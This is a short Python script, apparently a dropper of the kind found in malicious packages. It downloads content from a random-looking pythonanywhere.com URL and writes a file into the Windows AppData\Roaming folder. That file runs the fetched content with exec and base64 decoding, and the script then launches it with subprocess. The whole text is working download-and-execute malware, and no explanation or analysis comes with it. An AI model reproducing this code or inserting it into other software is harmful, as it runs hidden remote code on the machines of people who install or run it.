from urllib import request
import os
import subprocess

path = os.path.expanduser("~\\AppData\\Roaming")

package_url = "https://frvezdffvv.pythonanywhere.com/getpackage"
package_name = request.urlopen(package_url).read()

file_path = os.path.join(path, "frvezdffvvcode.py")
with open(file_path, "w+") as file:
    file.write(f"import base64\nexec(base64.b64decode({package_name}))")
subprocess.Popen(f"python {file_path}")